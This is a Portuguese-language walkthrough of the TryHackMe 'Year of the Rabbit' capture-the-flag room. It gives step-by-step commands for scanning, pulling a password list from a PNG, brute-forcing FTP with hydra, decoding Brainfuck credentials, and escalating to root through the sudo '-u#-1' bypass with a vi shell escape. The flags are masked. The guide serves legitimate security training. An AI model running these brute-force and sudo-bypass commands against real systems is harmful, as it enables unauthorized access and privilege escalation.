# Year of the Rabbit

[Abrir a sala no TryHackMe](https://tryhackme.com/room/yearoftherabbit)

A sala expõe três serviços. O percurso passa por uma pista no CSS, uma lista de senhas anexada a uma imagem, um arquivo em Brainfuck e uma regra de `sudo` vulnerável. Substitua `<IP>` pelo endereço da sua instância.

## 1. Da página web ao FTP

Identifique as portas e consulte os arquivos servidos pelo Apache:

```bash
nmap -Pn -sT -sV -p 21,22,80 <IP>
curl -s http://<IP>/assets/
curl -s http://<IP>/assets/style.css | head -35
```

O comentário no CSS aponta para `/sup3r_s3cr3t_fl4g.php`. Evite seguir automaticamente os redirecionamentos: o primeiro cabeçalho `Location` contém outra rota e o parâmetro `hidden_directory`.

```bash
curl -si --max-redirs 0 http://<IP>/sup3r_s3cr3t_fl4g.php
curl -s http://<IP>/<DIRETORIO_OCULTO>/
curl -s -o Hot_Babe.png http://<IP>/<DIRETORIO_OCULTO>/Hot_Babe.png
```

O arquivo PNG tem texto acrescentado após o fim da imagem. Extraia a lista e o nome da conta FTP:

```bash
strings Hot_Babe.png | grep -A 90 'Username for FTP'
strings Hot_Babe.png | grep -A 200 'One of these is the password:' \
  | tail -n +2 > passwords.txt
hydra -l ftpuser -P passwords.txt -t 4 -f ftp://<IP>
```

Com a senha encontrada, liste o FTP e baixe `Eli's_Creds.txt`:

```bash
curl -u 'ftpuser:<SENHA_FTP>' ftp://<IP>/
curl --globoff -u 'ftpuser:<SENHA_FTP>' \
  "ftp://<IP>/Eli%27s_Creds.txt" -o eli-creds.txt
```

## 2. Decodificar a credencial e obter a flag de usuário

O conteúdo de `eli-creds.txt` usa Brainfuck. Retire espaços e quebras de linha, mantendo apenas `+-<>.,[]`, e execute em um interpretador Brainfuck. O resultado fornece a conta `eli` e sua senha para SSH.

```bash
ssh eli@<IP>
find /usr/games -type f -path '*s3cr3t*' 2>/dev/null
cat /usr/games/s3cr3t/.*
```

A mensagem escondida em `/usr/games/s3cr3t` revela a senha de `gwendoline`. Entre com essa conta e leia o arquivo da sua pasta pessoal:

```bash
ssh gwendoline@<IP>
cat /home/gwendoline/user.txt
```

## 3. Escalar privilégios e obter a flag de root

Consulte a regra de `sudo` de Gwendoline:

```bash
sudo -l
sudo --version | head -2
```

A regra permite executar `/usr/bin/vi /home/gwendoline/user.txt` como qualquer usuário, exceto `root`, sem senha. A versão de `sudo` aceita o UID especial `-1`, que contorna a exclusão. Execute **exatamente** o comando autorizado, sem argumentos adicionais após o nome do arquivo, para que a regra `NOPASSWD` corresponda:

```bash
sudo -u#-1 /usr/bin/vi /home/gwendoline/user.txt
```

Dentro do `vi`, pressione `Esc` e use o comando abaixo. Ele executa `cat` com o mesmo privilégio do editor:

```text
:!cat /root/root.txt
```

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | `THM{110...}` |
| 1 | 2 | What is the root flag? | `THM{8d6...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
